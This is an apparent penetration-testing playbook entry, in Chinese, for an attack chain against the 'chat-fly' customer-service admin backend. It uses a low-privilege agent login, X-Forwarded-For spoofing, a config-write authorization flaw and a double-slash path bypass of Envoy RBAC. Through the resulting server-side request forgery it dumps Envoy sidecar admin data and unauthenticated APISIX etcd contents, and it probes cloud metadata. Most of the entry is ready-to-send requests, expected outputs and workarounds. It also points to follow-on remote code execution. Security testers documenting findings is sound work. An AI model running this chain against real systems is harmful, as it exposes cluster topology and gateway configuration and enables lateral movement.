# chat-fly 客服后台 third_proxy → Envoy sidecar admin / APISIX etcd 只读侦察（集群拓扑 + 网关配置泄露）

## 一句话
`/v1/admin/agent/set_config` 可改写 `third_party_app_config.endpoint`（写侧 BFLA），
`//v1/admin/agent/third_proxy` 按该 endpoint 发 **POST** 并把上游正文放进 `data.response`。
由于出站发生在应用 Pod 内，把 endpoint 指向 `http://127.0.0.1:15000`（本 Pod 的 Envoy sidecar
admin）或 `http://<svc>.svc.cluster.local:2379`（APISIX etcd），即可零成本读出
**K8s 集群全量服务/pod 拓扑** 与 **全量网关路由/upstream 配置**。属纯读侦察面，不写不破坏。

## 前置条件
1. 任一有效坐席会话：`POST /v1/admin/login {"username":"<AGENT_ACCOUNT>","password":"<REDACTED>","code":""}`
   → `data.token`。实测登录不校验图形验证码（`code` 传空串）；最低权限「前端客服」即可写配置。
2. 票据非 `whitelist=*` 时带 `X-Forwarded-For: <该坐席自身出口公网 IP>`（服务端直接采信）。
3. **路径绕过**：单斜杠 `/v1/admin/agent/third_proxy` 被边缘 Envoy RBAC 拦成 403（19B
   `RBAC: access denied`，无 `x-envoy-upstream-service-time`）；改用 `//v1/admin/agent/third_proxy`。
4. 用 curl/python 直连（浏览器 fetch 无法设 XFF）；平台记录代理常对该目标 10s 超时，先 `--noproxy '*'`。
5. 前提是 third_proxy 通道已确认可用（见条目 `chatfly-admin-agent-thirdproxy-config-driven-ssrf-echo`）。

## 步骤

### 0) 取票 + 存档原配置（必须，用于回滚）
```http
POST /v1/admin/agent/get_config HTTP/1.1
Authorization: Bearer <TOKEN>
Content-Type: application/json

{"name":"third_party_app_config"}
```
→ `data.configValue.third_party_app_config` 形如
`{"appId":"<APPID>","endpoint":"http://<ORIG_UPSTREAM>:<PORT>","isEnable":true,"appSecret":"<REDACTED>","ruleConfig":"..."}`
逐字存成 `tp_orig.txt`。`value` 必须传**字符串化 JSON**，漏字段会写坏配置。

### 1) 打本 Pod 的 Envoy sidecar admin（127.0.0.1:15000）
```http
POST /v1/admin/agent/set_config
{"name":"third_party_app_config","value":"<tp_orig，仅 endpoint 改为 http://127.0.0.1:15000>"}

POST //v1/admin/agent/third_proxy
{"url":"/server_info","body":"{}"}
```
→ `200 {"code":0,"data":{"response":"{ \"version\": \"<hash>/1.38.1-dev/Clean/RELEASE/BoringSSL\", \"state\": \"LIVE\", ... }"}}`
（判活：见 version/state；15000 不需任何鉴权）

### 2) 拉集群拓扑
```http
POST //v1/admin/agent/third_proxy
{"url":"/clusters","body":"{}"}
```
→ `data.response` 明文列出全部 outbound cluster 与 pod IP，典型条目：
- `outbound|8081||agent-service.<ns>.svc.cluster.local => 10.2.x.x:8081`（每服务多 pod）
- `apisix-admin` :9180（多 pod）、`apisix-etcd` :2379（多 pod）、`istiod` :15014
- `kube-apiserver 10.2.x.x:443`（内网 API Server 坐标）

```http
POST //v1/admin/agent/third_proxy
{"url":"/config_export","body":"{}"}
```
→ 约 700KB+ 的 listeners/routes/clusters 全量配置（SDS 私钥被 Envoy 脱敏为定长占位，拿不到私钥）。

> 探针技巧：`/clusters?format=json`、`/listeners`、`/config_dump`、`/stats?filter=...` 同理可读；
> `/quitquitquit`、`/logging` 等写/改端点属副作用，按纪律不要碰。

### 3) 读 APISIX etcd（2379 无鉴权）
```http
POST /v1/admin/agent/set_config
{"name":"third_party_app_config","value":"<tp_orig，endpoint 改为 http://apisix-etcd.<ns>.svc.cluster.local:2379>"}

POST //v1/admin/agent/third_proxy
{"url":"/v3/kv/range","body":"{\"key\":\"L2FwaXNpeC8=\",\"range_end\":\"L2FwaXNpeDA=\"}"}
```
- `key` / `range_end` 为 base64：`L2FwaXNpeC8=` = `/apisix/`，`L2FwaXNpeDA=` = `/apisix0`（前缀扫描）。
- 回显 `200 code:0`，`data.response` 为 etcd JSON：`header.cluster_id/member_id` + `kvs[]`，
  value 全为 base64 的 APISIX 对象。
- 解出结果：routes（含 `host` → `upstream` 映射，可还原对外域名与后端服务对应关系）、upstreams；
  consumers/ssls/plugin_configs/global_rules/secrets 若为空则是未启用（不等于不存在凭据）。
- 注意：**etcd 写侧（/v3/kv/put）属破坏性操作**，本条目只覆盖读；需要写→RCE 见关联条目。

### 4) 强制回滚（必做）
把第 0 步的原始 JSON 逐字写回 `set_config`，`get_config` 回读比对（RAW_EQUAL/逐字段相等），
再打一次 `//third_proxy {"url":"/health"}` 确认恢复原 endpoint 的既有行为
（原上游不可达时应回到 `{"code":10005,...}` 且耗时回升）。

## 判据
- Envoy：`/server_info` 返回含 `version`、`state: LIVE` 的 JSON → sidecar admin 无鉴权可读。
- 拓扑：`/clusters` 的 `data.response` 含 `outbound|` 前缀与 `:8081/9180/2379/15014/443` 等端口 → 真实集群拓扑。
- etcd：`/v3/kv/range` 返回 `kvs` 且 key 以 `/apisix/` 开头 → 配置中心无鉴权可读。
- 反向对照：恢复原 endpoint 后同一请求变 10005/超时，证明正文确由 endpoint 指向的服务产生。

## 失败时的常见原因 / 边界（同轮实测）
- 单斜杠路径 → Envoy 403 `RBAC: access denied`（必须 `//`）。
- `third_proxy` 只发 **POST** 且不透传自定义 method/header：传 `method:"GET"` 无效（etcd `/version` 仍 405
  Method Not Allowed）；想在 APISIX Admin 9180 上加 `X-API-KEY` 也无效（六种 header 字段写法一律
  `missing apikey`）→ **只读 HTTP POST 型端点，别指望带鉴权头打通管理 API**。
- `169.254.169.254` 返回空 body（IMDSv2 强制 PUT 取 token，本通道无法发 PUT）→ 云凭据取不到。
- `https://kubernetes.default.svc` TLS 校验失败（不校验证书的开关没有）→ K8s API 打不通。
- 业务服务 8081 返回 Envoy `remote reset`（mTLS）→ 只能看拓扑，不能直连业务 RPC。
- 内部裸 IP:非标端口常见 connect timeout，属正常（目标侧无路由/防火墙）。
- 忘记回滚 = 把线上 third_party 上游改指向，属生产影响，收工前必须回读校验。

## 影响面 / 定级
- 一个客服后台会话即可枚举生产 K8s 集群内全部服务、pod IP、API Server 坐标与网关全量路由/upstream，
  为内网横向、网关篡改、租户边界分析提供完整情报面。
- 本身是**只读信息泄露**（high）；与可写 etcd 叠加可升级为网关 Pod 命令执行（critical，见关联条目）。
- 根因两条：`set_config` 写侧 BFLA（任意坐席可改全站配置）+ 对 Pod 内回环/sidecar 管理面无网络隔离。

## 关联条目
- third_proxy 通道本身（判据/回滚/对照）：`chatfly-admin-agent-thirdproxy-config-driven-ssrf-echo`
- etcd 写 → serverless 路由 → 网关 Pod RCE：`chatfly-apisix-etcd-unauth-route-injection-serverless-rce`
- `//` 路径绕 Envoy RBAC：`envoy-rbac-literal-path-doubleslash-matrix-bypass-third-prox`
- 写侧 BFLA 升超管：`chatfly-apiv2-admin-agent-bfla-frontdesk-to-superadmin-takeo`